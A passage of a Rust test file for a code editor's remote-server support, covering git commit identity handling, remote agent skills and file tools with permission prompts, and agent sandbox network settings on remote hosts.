        let repository = headless_project.read_with(server_cx, |headless_project, cx| {
            headless_project
                .git_store
                .read(cx)
                .repositories()
                .values()
                .next()
                .expect("the host has the repository")
                .clone()
        });
        let identity = repository.update(server_cx, |repository, _| {
            repository.send_job("read the identity", None, |state, _| async move {
                match state {
                    project::git_store::RepositoryState::Local(local) => local.backend.identity(),
                    project::git_store::RepositoryState::Remote(_) => None,
                }
            })
        });
        identity
    };

    pick("ada@work.example", true, cx);
    settle(cx, server_cx);
    assert_eq!(status(cx), Some(RemoteGitAccountStatus::Applied));
    let identity = host_identity(server_cx)
        .await
        .unwrap()
        .expect("the host was told the account");
    assert_eq!(identity.name, "Ada Work");
    assert_eq!(
        identity
            .https_login
            .as_ref()
            .map(|login| login.login.as_str()),
        Some("ada-work"),
        "the host's credential helpers stand aside for the login"
    );
    assert_eq!(
        identity.ssh_key, None,
        "a key path of the client stays there"
    );
    commit("as the account", cx).await.unwrap().unwrap();
    assert_eq!(
        git(&work_dir, &["log", "-1", "--format=%an <%ae>|%cn <%ce>"]),
        "Ada Work <ada@work.example>|Ada Work <ada@work.example>"
    );

    // The host's own user settings, which a remote server is sent too, pick nothing there.
    pick("ada@work.example", false, cx);
    settle(cx, server_cx);
    assert_eq!(host_identity(server_cx).await.unwrap(), None);
    commit("as the host's git", cx).await.unwrap().unwrap();
    assert_eq!(
        git(&work_dir, &["log", "-1", "--format=%an <%ae>"]),
        "Host User <host@example.com>"
    );

    // A host that does not take the account.
    server_cx.update(|cx| cx.set_global(IgnoreGitAccountIdentityForTests));
    pick("ada@other.example", true, cx);
    settle(cx, server_cx);
    assert!(
        matches!(status(cx), Some(RemoteGitAccountStatus::NotApplied { .. })),
        "{:?}",
        status(cx)
    );
    let error = commit("must not be made", cx).await.unwrap().unwrap_err();
    assert!(
        format!("{error:#}").contains("not in effect on the remote host"),
        "{error:#}"
    );
    let output = repository
        .update(cx, |repository, _| {
            repository.run_git_command(
                vec![
                    "commit".to_string(),
                    "--allow-empty".to_string(),
                    "-m".to_string(),
                    "must not be made either".to_string(),
                ],
                None,
            )
        })
        .await
        .unwrap();
    assert!(output.is_err(), "{output:?}");
    assert_eq!(
        git(&work_dir, &["log", "-1", "--format=%s"]),
        "as the host's git"
    );
    // The multi-step rewrites make their commits with `commit-tree` and `rebase` inside one job,
    // past the check of `run_git_command`'s subcommand.
    let head = git(&work_dir, &["rev-parse", "HEAD"]);
    let reworded = repository
        .update(cx, |repository, cx| {
            repository.reword_commit(head.clone(), "must not be reworded".to_string(), cx)
        })
        .await
        .unwrap();
    let error = reworded.unwrap_err();
    assert!(
        format!("{error:#}").contains("not in effect on the remote host"),
        "{error:#}"
    );
    assert_eq!(git(&work_dir, &["rev-parse", "HEAD"]), head);

    // The host cannot set the account of the client's repositories either.
    let session = headless_project.read_with(server_cx, |headless_project, _| {
        headless_project.session.clone()
    });
    let repository_id = repository.read_with(cx, |repository, _| repository.id.to_proto());
    let from_the_host = session.request(proto::SetGitAccountIdentity {
        project_id: proto::REMOTE_SERVER_PROJECT_ID,
        repository_id,
        identity: None,
    });
    settle(cx, server_cx);
    assert!(from_the_host.await.is_err());

    // Picking git's own configuration again commits as the host's git, as the picker says.
    pick("ada@other.example", false, cx);
    settle(cx, server_cx);
    commit("as the host's git again", cx)
        .await
        .unwrap()
        .unwrap();
    assert_eq!(
        git(&work_dir, &["log", "-1", "--format=%s|%an"]),
        "as the host's git again|Host User"
    );

    // An account the host took stays in effect there until it takes git's own configuration,
    // so a switch back that does not reach it refuses commits too.
    server_cx.update(|cx| cx.remove_global::<IgnoreGitAccountIdentityForTests>());
    pick("ada@work.example", true, cx);
    settle(cx, server_cx);
    assert_eq!(status(cx), Some(RemoteGitAccountStatus::Applied));
    server_cx.update(|cx| cx.set_global(IgnoreGitAccountIdentityForTests));
    pick("ada@work.example", false, cx);
    settle(cx, server_cx);
    assert!(
        matches!(
            status(cx),
            Some(RemoteGitAccountStatus::NotApplied {
                commits_refused: true,
                ..
            })
        ),
        "{:?}",
        status(cx)
    );
    let error = commit("must not be made as the account", cx)
        .await
        .unwrap()
        .unwrap_err();
    assert!(
        format!("{error:#}").contains("not in effect on the remote host"),
        "{error:#}"
    );
    assert_eq!(
        git(&work_dir, &["log", "-1", "--format=%s"]),
        "as the host's git again"
    );
}

/// ADR-F90: the host says which repositories the user opened (there when the folder was opened,
/// or made with the editor's `git init`), and the client goes by what the host says.
#[gpui::test]
async fn test_remote_repositories_opened_by_user(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": { ".git": {}, "README.md": "# project 1" },
            "project2": { "README.md": "# project 2" },
            "project3": { "README.md": "# project 3" },
        }),
    )
    .await;
    let (project, _headless_project) = init_test(&fs, cx, server_cx).await;
    for root in [
        path!("/code/project1"),
        path!("/code/project2"),
        path!("/code/project3"),
    ] {
        project
            .update(cx, |project, cx| {
                project.find_or_create_worktree(root, true, cx)
            })
            .await
            .unwrap();
    }
    cx.run_until_parked();

    // Made in the session by something other than the editor, and by the editor.
    fs.create_dir(Path::new(path!("/code/project2/.git")))
        .await
        .unwrap();
    project
        .update(cx, |project, cx| {
            project.git_init(
                Path::new(path!("/code/project3")).into(),
                "main".to_string(),
                cx,
            )
        })
        .await
        .unwrap();
    cx.run_until_parked();

    let opened_by_user = |root: &str, cx: &mut TestAppContext| {
        project.read_with(cx, |project, cx| {
            let git_store = project.git_store().read(cx);
            let repository = git_store
                .repositories()
                .values()
                .find(|repository| {
                    repository.read(cx).work_directory_abs_path.as_ref() == Path::new(root)
                })
                .unwrap_or_else(|| panic!("no repository at {root}"))
                .clone();
            git_store.repository_opened_by_user(&repository, cx)
        })
    };
    assert!(opened_by_user(path!("/code/project1"), cx));
    assert!(!opened_by_user(path!("/code/project2"), cx));
    assert!(opened_by_user(path!("/code/project3"), cx));
}

#[gpui::test]
async fn test_remote_git_status_error_reaches_client(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {
                ".git": {},
                "README.md": "# project 1",
            },
        }),
    )
    .await;
    let dot_git = Path::new(path!("/code/project1/.git"));
    let status_error =
        "git status failed: error: unknown option `no-renames'\nusage: git status [<options>]";
    fs.set_status_error(dot_git, Some(status_error.to_owned()));

    let (project, _headless_project) = init_test(&fs, cx, server_cx).await;
    project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .unwrap();
    cx.run_until_parked();

    let repository = project.update(cx, |project, cx| project.active_repository(cx).unwrap());
    repository.read_with(cx, |repository, _| {
        assert_eq!(repository.status_error.as_deref(), Some(status_error));
        assert!(repository.statuses_by_path.is_empty());
    });

    fs.set_status_error(dot_git, None);
    cx.run_until_parked();

    repository.read_with(cx, |repository, _| {
        assert_eq!(repository.status_error, None);
        assert!(!repository.statuses_by_path.is_empty());
    });
}

#[gpui::test]
async fn test_remote_git_open_error_reaches_client(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {
                ".git": {},
                "README.md": "# project 1",
            },
        }),
    )
    .await;
    fs.with_git_state(Path::new(path!("/code/project1/.git")), false, |state| {
        state.simulated_open_error = Some("no git binary available".to_owned());
    })
    .unwrap();

    let (project, _headless_project) = init_test(&fs, cx, server_cx).await;
    project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .unwrap();
    cx.run_until_parked();

    let repository = project.update(cx, |project, cx| project.active_repository(cx).unwrap());
    let status_error = repository
        .read_with(cx, |repository, _| repository.status_error.clone())
        .expect("the server's open failure should reach the client");
    assert!(
        status_error.contains("no git binary available"),
        "unexpected error: {status_error}"
    );
}

#[gpui::test]
async fn test_remote_agent_fs_tool_calls(cx: &mut TestAppContext, server_cx: &mut TestAppContext) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/project"),
        json!({
            "a.txt": "A",
            "b.txt": "B",
        }),
    )
    .await;

    let (project, _headless_project) = init_test(&fs, cx, server_cx).await;
    project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/project"), true, cx)
        })
        .await
        .unwrap();

    let action_log = cx.new(|_| action_log::ActionLog::new(project.clone()));

    let input = ReadFileToolInput {
        path: "project/b.txt".into(),
        start_line: None,
        end_line: None,
    };
    let read_tool = Arc::new(ReadFileTool::new(project, action_log, true));
    let (event_stream, _) = ToolCallEventStream::test();

    let exists_result = cx.update(|cx| {
        read_tool
            .clone()
            .run(ToolInput::resolved(input), event_stream.clone(), cx)
    });
    let output = exists_result.await.unwrap();
    assert_eq!(
        output,
        LanguageModelToolResultContent::Text("     1\tB".into())
    );

    let input = ReadFileToolInput {
        path: "project/c.txt".into(),
        start_line: None,
        end_line: None,
    };
    let does_not_exist_result =
        cx.update(|cx| read_tool.run(ToolInput::resolved(input), event_stream, cx));
    does_not_exist_result.await.unwrap_err();
}

#[gpui::test]
async fn test_adding_remote_skill(cx: &mut TestAppContext, server_cx: &mut TestAppContext) {
    use acp_thread::AgentConnection as _;

    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/project"),
        json!({
            ".agents": {
                "skills": {
                    "test-skill": {
                        "SKILL.md": "---\nname: test-skill\ndescription: test description\n---\ntest body"
                    }
                }
            }
        }),
    )
    .await;

    let (project, _headless_project) = init_test(&fs, cx, server_cx).await;
    cx.update(|cx| {
        LanguageModelRegistry::test(cx);
    });
    let (_worktree, _rel_path) = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/project"), true, cx)
        })
        .await
        .unwrap();
    cx.run_until_parked();
    let thread_store = cx.new(|cx| ThreadStore::new(cx));
    let agent = cx.update(|cx| NativeAgent::new(thread_store, Templates::new(), fs.clone(), cx));
    let connection = Rc::new(NativeAgentConnection(agent.clone()));
    let _acp_thread = cx
        .update(|cx| {
            connection.clone().new_session(
                project.clone(),
                PathList::new(&[Path::new("/project")]),
                cx,
            )
        })
        .await
        .unwrap();
    cx.run_until_parked();

    let skill_tool = Arc::new(SkillTool::with_body_resolver(
        skills_resolver_for_project(agent.downgrade(), project.entity_id()),
        skill_body_resolver_for_project(project.clone(), fs.clone()),
    ));
    let (event_stream, mut event_stream_rx) = ToolCallEventStream::test();

    let input = SkillToolInput {
        name: "test-skill".into(),
    };
    let task = cx.update(|cx| {
        skill_tool
            .clone()
            .run(ToolInput::resolved(input), event_stream.clone(), cx)
    });

    // The project-local skill is not a built-in, so the tool requests
    // authorization. Approve it so the tool can proceed.
    let authorization = event_stream_rx.expect_authorization().await;
    authorization
        .response
        .send(acp_thread::SelectedPermissionOutcome::new(
            agent_client_protocol::v2::schema::PermissionOptionId::new("allow"),
            agent_client_protocol::v2::schema::PermissionOptionKind::AllowOnce,
        ))
        .unwrap();

    let output = task.await.unwrap();
    cx.run_until_parked();
    let expected = format!(
        concat!(
            "<skill_content name=\"test-skill\">\n",
            "<source>project-local</source>\n",
            "<worktree>project</worktree>\n",
            "<directory>{}</directory>\n",
            "Relative paths in this skill resolve against <directory>.\n",
            "\n",
            "test body\n",
            "</skill_content>\n",
        ),
        path!("/project/.agents/skills/test-skill"),
    );
    assert_eq!(output, SkillToolOutput::Found { rendered: expected });

    fs.create_dir(Path::new(path!("/project/.agents/skills/test-2")))
        .await
        .unwrap();
    fs.insert_file(
        path!("/project/.agents/skills/test-2/SKILL.md"),
        "---\nname: test-2\ndescription: test description\n---\ntest body"
            .as_bytes()
            .into(),
    )
    .await;

    cx.run_until_parked();
    cx.update(|cx| connection.refresh_skills_for_project(project, cx));
    cx.run_until_parked();

    let input2 = SkillToolInput {
        name: "test-2".into(),
    };
    let task = cx.update(|cx| {
        skill_tool
            .clone()
            .run(ToolInput::resolved(input2), event_stream.clone(), cx)
    });

    let authorization = event_stream_rx.expect_authorization().await;
    authorization
        .response
        .send(acp_thread::SelectedPermissionOutcome::new(
            agent_client_protocol::v2::schema::PermissionOptionId::new("allow"),
            agent_client_protocol::v2::schema::PermissionOptionKind::AllowOnce,
        ))
        .unwrap();

    let output = task.await.unwrap();
    let expected2 = format!(
        concat!(
            "<skill_content name=\"test-2\">\n",
            "<source>project-local</source>\n",
            "<worktree>project</worktree>\n",
            "<directory>{}</directory>\n",
            "Relative paths in this skill resolve against <directory>.\n",
            "\n",
            "test body\n",
            "</skill_content>\n",
        ),
        path!("/project/.agents/skills/test-2"),
    );
    assert_eq!(
        output,
        SkillToolOutput::Found {
            rendered: expected2
        }
    );
}

/// ADR-F96 stage 4: a remote project with a folder, on a host that reports
/// `server_binary` as its installed server (and so its sandbox helper).
async fn project_for_network_choice(
    server_binary: Option<Arc<util::rel_path::RelPath>>,
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) -> (Entity<Project>, Entity<HeadlessProject>, String) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(path!("/project"), json!({})).await;
    let (project, headless) =
        init_test_with_server_binary(fs, server_binary, |_, _| {}, cx, server_cx).await;
    project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/project"), true, cx)
        })
        .await
        .expect("the folder opens");
    cx.run_until_parked();
    cx.update(|cx| {
        LanguageModelRegistry::test(cx);
    });
    let keys =
        cx.update(|cx| project::agent_sandbox::project_thread_defaults_keys(project.read(cx), cx));
    let [key] = keys.as_slice() else {
        panic!("one folder has one key: {keys:?}");
    };
    assert!(
        key.starts_with("mock:") && key.contains('#'),
        "a remote folder is kept under its host's connection: {key}"
    );
    (project, headless, key.clone())
}

fn set_network_choice_settings(
    default_key: Option<&str>,
    all_hosts: bool,
    cx: &mut TestAppContext,
) {
    let mut defaults = serde_json::Map::new();
    if let Some(key) = default_key {
        defaults.insert(key.to_string(), json!({ "network": false }));
    }
    let settings = json!({ "agent": {
        "sandbox_permissions": {
            "allow_unrestricted_network": true,
            "allow_all_hosts": all_hosts,
        },
        "project_thread_defaults": defaults,
    }})
    .to_string();
    cx.update(|cx| {
        SettingsStore::update_global(cx, |store, cx| {
            store
                .set_user_settings(&settings, cx)
                .result()
                .expect("valid user settings");
        });
    });
}

fn native_thread_for(project: &Entity<Project>, cx: &mut TestAppContext) -> Entity<agent::Thread> {
    cx.update(|cx| {
        cx.new(|cx| {
            agent::Thread::new(
                project.clone(),
                cx.new(|_cx| Default::default()),
                cx.new(|cx| {
                    agent::ContextServerRegistry::new(project.read(cx).context_server_store(), cx)
                }),
                Templates::new(),
                None,
                cx,
            )
        })
    })
}

/// ADR-F96 stage 4: on a remote host whose commands its own sandbox helper confines (and keeps
/// inside the editor-wide allowlist), a thread's network choice counts as it does locally, and a
/// new thread starts from the default kept under the host's key.
#[gpui::test]
async fn test_thread_network_choice_counts_on_a_remote_host_with_a_sandbox_helper(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let helper = rel_path(".zed_server/forgekairos-remote-server-dev-0.0.0").into_arc();
    let (project, _headless, key) = project_for_network_choice(Some(helper), cx, server_cx).await;
    cx.update(|cx| {
        assert!(project.read(cx).remote_supports_agent_sandbox(cx));
        assert!(project::agent_sandbox::thread_network_choice_applies(
            project.read(cx),
            cx
        ));
    });

    let (_, folder) = key.split_once('#').expect("the key names the folder");
    for elsewhere in [
        folder.to_string(),
        format!("ssh:user@another-host:#{folder}"),
    ] {
        set_network_choice_settings(Some(&elsewhere), false, cx);
        cx.update(|cx| {
            assert_eq!(
                project::agent_sandbox::project_default_network(project.read(cx), cx),
                None,
                "the same folder on another host is another folder: {elsewhere}"
            );
        });
    }

    set_network_choice_settings(Some(&key), false, cx);
    cx.update(|cx| {
        assert_eq!(
            project::agent_sandbox::project_default_network(project.read(cx), cx),
            Some(false),
            "the default is read under the host's key"
        );
    });
    let thread = native_thread_for(&project, cx);
    cx.update(|cx| {
        let thread = thread.read(cx);
        assert_eq!(thread.network_choice(), Some(false));
        assert!(thread.network_choice_applies(cx));
        assert!(
            thread.network_restriction_turned_off(cx),
            "the thread starts with the restriction lifted, as its project's default says"
        );
    });

    set_network_choice_settings(None, true, cx);
    cx.update(|cx| thread.update(cx, |thread, cx| thread.set_network_choice(Some(true), cx)));
    cx.update(|cx| {
        assert!(
            !thread.read(cx).network_restriction_turned_off(cx),
            "a choice to keep the restriction wins over the settings' any host"
        );
    });
}

/// ADR-F96 stage 4: on a remote host without a sandbox helper of its own, nothing keeps a
/// command inside the editor-wide allowlist on the host, so a thread's network choice and the
/// project's default are ignored and the settings decide.
#[gpui::test]
async fn test_thread_network_choice_is_ignored_on_a_remote_host_without_a_sandbox_helper(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let (project, _headless, key) = project_for_network_choice(None, cx, server_cx).await;
    cx.update(|cx| {
        assert!(!project.read(cx).remote_supports_agent_sandbox(cx));
        assert!(!project::agent_sandbox::thread_network_choice_applies(
            project.read(cx),
            cx
        ));
    });

    set_network_choice_settings(Some(&key), false, cx);
    cx.update(|cx| {
        assert_eq!(
            project::agent_sandbox::project_default_network(project.read(cx), cx),
            None,
            "the default does not apply here"
        );
    });
    let thread = native_thread_for(&project, cx);
    cx.update(|cx| {
        let thread = thread.read(cx);
        assert_eq!(thread.network_choice(), None);
        assert!(!thread.network_restriction_turned_off(cx));
    });
    cx.update(|cx| thread.update(cx, |thread, cx| thread.set_network_choice(Some(false), cx)));
    cx.update(|cx| {
        assert!(
            !thread.read(cx).network_restriction_turned_off(cx),
            "a choice to lift the restriction is ignored, even though it is allowed"
        );
    });

    set_network_choice_settings(None, true, cx);
    cx.update(|cx| thread.update(cx, |thread, cx| thread.set_network_choice(Some(true), cx)));
    cx.update(|cx| {
        assert!(
            thread.read(cx).network_restriction_turned_off(cx),
            "the settings decide, whatever the thread chose"
        );
    });
}

struct RemoteSkillsTest {
    project: Entity<Project>,
    agent: Entity<NativeAgent>,
    connection: Rc<NativeAgentConnection>,
    acp_thread: Entity<acp_thread::AcpThread>,
    server_fs: Arc<FakeFs>,
    project_root: &'static Path,
    skills_dir: PathBuf,
}

impl RemoteSkillsTest {
    /// With no `remote_skills`, the remote has no `~/.agents/skills`.
    async fn new(
        remote_skills: &[&str],
        cx: &mut TestAppContext,
        server_cx: &mut TestAppContext,
    ) -> Self {
        use acp_thread::AgentConnection as _;

        let project_root = Path::new(path!("/project"));
        let skills_dir = agent_skills::global_skills_dir();
        let server_fs = FakeFs::new(server_cx.executor());
        server_fs.insert_tree(project_root, json!({})).await;
        for name in remote_skills {
            server_fs
                .insert_tree(skills_dir.join(name), skill_dir(name))
                .await;
        }
        // The same path on this machine holds a different skill.
        let local_fs = FakeFs::new(cx.executor());
        local_fs
            .insert_tree(skills_dir.join("local-skill"), skill_dir("local-skill"))
            .await;

        let (project, _headless_project) = init_test(&server_fs, cx, server_cx).await;
        cx.update(|cx| {
            LanguageModelRegistry::test(cx);
        });
        project
            .update(cx, |project, cx| {
                project.find_or_create_worktree(project_root, true, cx)
            })
            .await
            .unwrap();
        cx.run_until_parked();
        let thread_store = cx.new(|cx| ThreadStore::new(cx));
        let agent = cx.update(|cx| NativeAgent::new(thread_store, Templates::new(), local_fs, cx));
        let connection = Rc::new(NativeAgentConnection(agent.clone()));
        let acp_thread = cx
            .update(|cx| {
                connection
                    .clone()
                    .new_session(project.clone(), PathList::new(&[project_root]), cx)
            })
            .await
            .unwrap();
        cx.run_until_parked();
        Self {
            project,
            agent,
            connection,
            acp_thread,
            server_fs,
            project_root,
            skills_dir,
        }
    }

    async fn add_remote_skill(&self, name: &str, cx: &mut TestAppContext) {
        self.server_fs
            .insert_tree(self.skills_dir.join(name), skill_dir(name))
            .await;
        cx.run_until_parked();
    }

    /// Like focusing the agent input.
    fn refresh(&self, cx: &mut TestAppContext) {
        cx.update(|cx| {
            self.connection
                .refresh_skills_for_project(self.project.clone(), cx)
        });
        cx.run_until_parked();
    }

    /// The remote's skills have different names than the local `local-skill`.
    fn global_skills(&self, cx: &mut TestAppContext) -> Vec<String> {
        let session_id = self
            .acp_thread
            .read_with(cx, |thread, _| thread.session_id().clone());
        cx.update(|cx| {
            self.connection
                .available_skills(&session_id, cx)
                .into_iter()
                .filter(|skill| skill.source == "global")
                .map(|skill| skill.name)
                .collect()
        })
    }

    /// Runs the `skill` tool the way the model would, and returns the
    /// rendered skill.
    async fn run_skill_tool(&self, name: &str, cx: &mut TestAppContext) -> String {
        let skill_tool = Arc::new(SkillTool::with_body_resolver(
            skills_resolver_for_project(self.agent.downgrade(), self.project.entity_id()),
            skill_body_resolver_for_project(self.project.clone(), FakeFs::new(cx.executor())),
        ));
        let (event_stream, mut event_stream_rx) = ToolCallEventStream::test();
        let task = cx.update(|cx| {
            skill_tool.run(
                ToolInput::resolved(SkillToolInput { name: name.into() }),
                event_stream,
                cx,
            )
        });
        allow_tool_call(&mut event_stream_rx).await;
        let SkillToolOutput::Found { rendered } = task.await.unwrap() else {
            panic!("{name} should be found");
        };
        rendered
    }
}

fn skill_dir(name: &str) -> serde_json::Value {
    json!({ "SKILL.md": format!("---\nname: {name}\ndescription: test skill\n---\n{name} body") })
}

#[gpui::test]
async fn test_remote_global_skills_come_from_the_remote(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let test = RemoteSkillsTest::new(&["remote-skill"], cx, server_cx).await;

    assert_eq!(test.global_skills(cx), ["remote-skill"]);
    cx.update(|cx| {
        let index = cx.global::<SkillIndex>();
        assert!(index.global_skills.is_empty());
        let remote_skills = &index.remote_global_skills[&test.project.entity_id()];
        assert_eq!(remote_skills.len(), 1);
        assert_eq!(remote_skills[0].name, "remote-skill");
    });

    let rendered = test.run_skill_tool("remote-skill", cx).await;
    assert!(rendered.contains("remote-skill body"), "got: {rendered}");

    test.add_remote_skill("added-skill", cx).await;
    assert_eq!(test.global_skills(cx), ["added-skill", "remote-skill"]);

    // Closing the window drops the thread, agent and project.
    let RemoteSkillsTest {
        project,
        agent,
        connection,
        acp_thread,
        ..
    } = test;
    let project_id = project.entity_id();
    let weak_project = project.downgrade();
    let weak_agent = agent.downgrade();
    drop((acp_thread, connection, agent, project));
    // Dropped entities are only freed when effects are next flushed.
    cx.update(|_| {});
    cx.run_until_parked();
    weak_agent.assert_released();
    weak_project.assert_released();
    cx.update(|cx| {
        assert!(
            !cx.global::<SkillIndex>()
                .remote_global_skills
                .contains_key(&project_id),
            "a closed project's remote global skills should be removed"
        );
    });
}

#[gpui::test]
async fn test_remote_global_skill_frontmatter_comes_from_the_remote(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let test = RemoteSkillsTest::new(&["remote-skill"], cx, server_cx).await;
    let long_description = "a".repeat(agent_skills::MAX_SKILL_DESCRIPTION_LEN + 1);
    test.server_fs
        .insert_tree(
            test.skills_dir.join("hidden-skill"),
            json!({
                "SKILL.md": format!(
                    "---\nname: hidden-skill\ndescription: {long_description}\ndisable-model-invocation: true\n---\nbody"
                )
            }),
        )
        .await;
    cx.run_until_parked();

    cx.update(|cx| {
        let index = cx.global::<SkillIndex>();
        let skill = index.remote_global_skills[&test.project.entity_id()]
            .iter()
            .find(|skill| skill.name == "hidden-skill")
            .expect("the remote's new skill should be listed");
        assert!(skill.disable_model_invocation);
        assert_eq!(skill.directory_path, test.skills_dir.join("hidden-skill"));
        assert_eq!(
            skill.skill_file_path,
            test.skills_dir.join("hidden-skill").join("SKILL.md")
        );
        assert_eq!(
            skill.load_warnings,
            [agent_skills::SkillLoadWarning::DescriptionTooLong {
                actual_len: agent_skills::MAX_SKILL_DESCRIPTION_LEN + 1,
                max_len: agent_skills::MAX_SKILL_DESCRIPTION_LEN,
            }]
        );
    });
}

#[gpui::test]
async fn test_remote_global_skill_load_errors_come_from_the_remote(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let test = RemoteSkillsTest::new(&["remote-skill"], cx, server_cx).await;
    let issues = Rc::new(RefCell::new(Vec::new()));
    let _subscription = cx.update(|cx| {
        let issues = issues.clone();
        cx.subscribe(
            &test.agent,
            move |_, event: &agent::SkillLoadingIssuesUpdated, _| {
                *issues.borrow_mut() = event.issues.clone();
            },
        )
    });
    test.server_fs
        .insert_tree(
            test.skills_dir.join("broken-skill"),
            json!({ "SKILL.md": "no frontmatter" }),
        )
        .await;
    cx.run_until_parked();

    assert_eq!(test.global_skills(cx), ["remote-skill"]);
    let issues = issues.borrow();
    let [issue] = issues.as_slice() else {
        panic!("expected one loading issue, got {issues:?}");
    };
    assert_eq!(issue.kind, agent::SkillLoadingIssueKind::LoadFailed);
    assert_eq!(
        issue.path,
        test.skills_dir.join("broken-skill").join("SKILL.md")
    );
}

#[gpui::test]
async fn test_remote_global_skills_dir_deleted_and_recreated(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let test = RemoteSkillsTest::new(&["remote-skill"], cx, server_cx).await;
    assert_eq!(test.global_skills(cx), ["remote-skill"]);

    test.server_fs
        .remove_dir(
            &test.skills_dir,
            fs::RemoveOptions {
                recursive: true,
                ignore_if_not_exists: false,
            },
        )
        .await
        .unwrap();
    cx.run_until_parked();
    assert!(test.global_skills(cx).is_empty());

    // The watch ended with the dir, so a refresh is what finds the recreated
    // dir and watches it again.
    test.add_remote_skill("new-skill", cx).await;
    test.refresh(cx);
    assert_eq!(test.global_skills(cx), ["new-skill"]);

    test.add_remote_skill("another-skill", cx).await;
    assert_eq!(test.global_skills(cx), ["another-skill", "new-skill"]);
}

#[gpui::test]
async fn test_agent_file_tools_reach_remote_global_skill_files(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let test = RemoteSkillsTest::new(&["remote-skill"], cx, server_cx).await;
    let remote_skill_dir = test.skills_dir.join("remote-skill");
    test.server_fs
        .insert_tree(
            remote_skill_dir.join("references"),
            json!({ "api.md": "remote reference" }),
        )
        .await;
    // This machine has its own skill at the same path, which must not be read.
    let local_fs = test
        .project
        .read_with(cx, |project, _| project.fs().clone())
        .as_fake();
    local_fs
        .insert_tree(
            test.skills_dir.join("local-only"),
            json!({ "SKILL.md": "local skill" }),
        )
        .await;

    let action_log = cx.new(|_| action_log::ActionLog::new(test.project.clone()));
    let read_tool = Arc::new(ReadFileTool::new(test.project.clone(), action_log, false));
    let read = |path: &str, cx: &mut TestAppContext| {
        let (event_stream, _) = ToolCallEventStream::test();
        let input = ReadFileToolInput {
            path: path.to_string(),
            start_line: None,
            end_line: None,
        };
        cx.update(|cx| {
            read_tool
                .clone()
                .run(ToolInput::resolved(input), event_stream, cx)
        })
    };
    assert_eq!(
        read("~/.agents/skills/remote-skill/references/api.md", cx)
            .await
            .unwrap(),
        LanguageModelToolResultContent::Text("     1\tremote reference".into())
    );
    read("~/.agents/skills/local-only/SKILL.md", cx)
        .await
        .expect_err("a skill only on this machine isn't in the remote project");

    let list_tool = Arc::new(ListDirectoryTool::new(test.project.clone()));
    let (event_stream, _) = ToolCallEventStream::test();
    let listing = cx
        .update(|cx| {
            list_tool.run(
                ToolInput::resolved(ListDirectoryToolInput {
                    path: remote_skill_dir.to_string_lossy().into_owned(),
                }),
                event_stream,
                cx,
            )
        })
        .await
        .unwrap();
    assert!(
        listing.contains(
            &remote_skill_dir
                .join("references")
                .to_string_lossy()
                .into_owned()
        ) && listing.contains(
            &remote_skill_dir
                .join("SKILL.md")
                .to_string_lossy()
                .into_owned()
        ),
        "got: {listing}"
    );
}

/// Answers a tool's permission prompt with "allow once".
async fn allow_tool_call(events: &mut ToolCallEventStreamReceiver) {
    events
        .expect_authorization()
        .await
        .response
        .send(acp_thread::SelectedPermissionOutcome::new(
            agent_client_protocol::v2::schema::PermissionOptionId::new("allow"),
            agent_client_protocol::v2::schema::PermissionOptionKind::AllowOnce,
        ))
        .unwrap();
}

/// Runs a tool that asks before touching agent skills, and allows it.
async fn run_tool_allowing_skill_access<T: AgentTool>(
    tool: Arc<T>,
    input: T::Input,
    cx: &mut TestAppContext,
) -> Result<T::Output, T::Output> {
    let (event_stream, mut events) = ToolCallEventStream::test();
    let task = cx.update(|cx| tool.run(ToolInput::resolved(input), event_stream, cx));
    if T::NAME == WriteFileTool::NAME {
        events.expect_update_fields().await;
    }
    allow_tool_call(&mut events).await;
    task.await
}

/// Creates, writes, copies, moves and deletes a remote global skill, naming
/// the skills directory as `skills_dir`. Every tool must ask first.
async fn run_write_tools_on_remote_global_skills(
    test: &RemoteSkillsTest,
    skills_dir: &str,
    cx: &mut TestAppContext,
) {
    let local_fs = test
        .project
        .read_with(cx, |project, _| project.fs().clone())
        .as_fake();
    let new_skill_dir = test.skills_dir.join("new-skill");

    let create_directory = Arc::new(CreateDirectoryTool::new(test.project.clone()));
    run_tool_allowing_skill_access(
        create_directory,
        serde_json::from_value(json!({ "path": format!("{skills_dir}/new-skill") })).unwrap(),
        cx,
    )
    .await
    .unwrap();
    assert!(test.server_fs.is_dir(&new_skill_dir).await);
    assert!(
        !local_fs.is_dir(&new_skill_dir).await,
        "the skill must not be created on this machine"
    );

    let session_id = test
        .acp_thread
        .read_with(cx, |thread, _| thread.session_id().clone());
    let thread = cx
        .update(|cx| test.connection.thread(&session_id, cx))
        .unwrap();
    let action_log = cx.new(|_| action_log::ActionLog::new(test.project.clone()));
    let language_registry = test
        .project
        .read_with(cx, |project, _| project.languages().clone());
    let write_file = Arc::new(WriteFileTool::new(
        test.project.clone(),
        thread.downgrade(),
        action_log.clone(),
        language_registry,
    ));
    run_tool_allowing_skill_access(
        write_file,
        WriteFileToolInput {
            path: PathBuf::from(format!("{skills_dir}/new-skill/SKILL.md")),
